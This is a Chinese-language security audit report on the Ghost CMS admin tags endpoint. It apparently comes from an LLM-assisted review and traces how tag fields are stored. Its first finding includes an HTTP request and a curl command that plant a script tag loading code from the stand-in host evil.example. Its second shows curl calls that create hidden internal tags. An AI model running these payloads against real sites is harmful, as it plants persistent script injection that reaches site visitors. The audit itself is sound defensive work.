# 接口审计报告

## 1. 审计入口
- 审计函数：`api.tags.add`
- 路由/URL：`POST /ghost/api/admin/tags`
- 文件位置：`ghost/core/core/server/web/api/endpoints/admin/routes.js`
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| JSON Body | `tags[0].*` | `frame.data.tags[0]` | tag 对象 | 是 | `name/slug/visibility/feature_image/...` |
| Query | `include` | `frame.options.include` | `count.posts` | 是 | 控制返回内容 |
| Header | `Authorization` / Cookie | Header | token/session | 是 | 后台认证 |

## 3. 数据流分析

1. 路由在 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):109 注册为 `POST /ghost/api/admin/tags`。
2. endpoint 位于 [ghost/core/core/server/api/endpoints/tags.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/tags.js):67 的 `add`：
   - `permissions: true`
   - 直接调用 `models.Tag.add(frame.data.tags[0], frame.options)`
3. `Tag.onSaving()` 位于 [ghost/core/core/server/models/tag.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/models/tag.js):92：
   - 若仅有 slug 没有 name，则自动把 slug 复用为 name
   - 若 `name` 以 `#` 开头，则强制 `visibility='internal'`
   - 对 `slug` 重新调用 `generateSlug()` 去重和清洗
4. `formatOnWrite()` 会处理 `feature_image/og_image/twitter_image/codeinjection_* /canonical_url` 等字段的 URL/HTML 转换。

## 4. 漏洞列表

### 漏洞 1: 新建标签支持 `codeinjection_*`、`canonical_url` 等高风险展示字段，后台被控后可作为持久化内容投放点
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  Tag 模型支持写入 `codeinjection_head`、`codeinjection_foot`、`canonical_url` 以及多个图片 URL 字段。虽然模型会做 transform-ready 处理，但这不是安全过滤。后台一旦被接管，攻击者可以通过创建恶意 tag 持久化前端注入或 SEO 污染内容。
- 漏洞触发数据流：
  `POST /ghost/api/admin/tags`
  -> `api.tags.add`
  -> `models.Tag.add`
  -> `Tag.formatOnWrite()/onSaving()`
  -> 持久化危险字段
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/tags HTTP/1.1
Host: target
Authorization: Ghost ADMIN_TOKEN
Content-Type: application/json

{
  "tags": [
    {
      "name": "promo",
      "codeinjection_head": "<script src='https://evil.example/x.js'></script>"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i 'https://target/ghost/api/admin/tags' \
  -X POST \
  -H 'Authorization: Ghost REDACTED' \
  -H 'Content-Type: application/json' \
  --data '{"tags":[{"name":"promo","codeinjection_head":"<script src=\"https://evil.example/x.js\"></script>"}]}'
```
- 影响：
  可把恶意前端注入或 SEO 污染持久化到标签资源。
- 利用前提：
  需要后台权限。
- 现有防护：
  slug 清洗、URL transform-ready 处理，但非安全净化。

### 漏洞 2: `#tag` 名称会被自动转换为 internal，可用于隐蔽创建内部标签体系
- 结论：存在
- 漏洞等级：低
- 漏洞原理：
  `onSaving()` 中若标签名以 `#` 开头，会自动把 `visibility` 改为 `internal`。这是产品设计，但也意味着攻击者可批量创建不易在公开侧暴露的内部标签，用于隐藏式内容编组、恶意标记或运营污染。
- 漏洞触发数据流：
  `name="#secret-campaign"`
  -> `Tag.onSaving()`
  -> `visibility='internal'`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/tags HTTP/1.1
Content-Type: application/json

{"tags":[{"name":"#secret-campaign"}]}
```
- 漏洞利用脚本或命令行：
```bash
curl -i 'https://target/ghost/api/admin/tags' \
  -X POST \
  -H 'Authorization: Ghost REDACTED' \
  -H 'Content-Type: application/json' \
  --data '{"tags":[{"name":"#secret-campaign"}]}'
```
- 影响：
  更偏隐蔽内容组织与后台污染能力。
- 利用前提：
  需要后台权限。

## 5. 待验证点
- Tag 字段级校验对 `codeinjection_*`、`canonical_url` 的允许范围。
- integration token 是否具备 tags.add 权限。
- internal/public tag 在后台 UI 中的审计可见性差异。

## 6. 结论
该接口的主要风险不是匿名利用，而是后台被控后可作为内容与 SEO 污染的持久化落点，尤其是危险展示字段和 internal tag 机制。
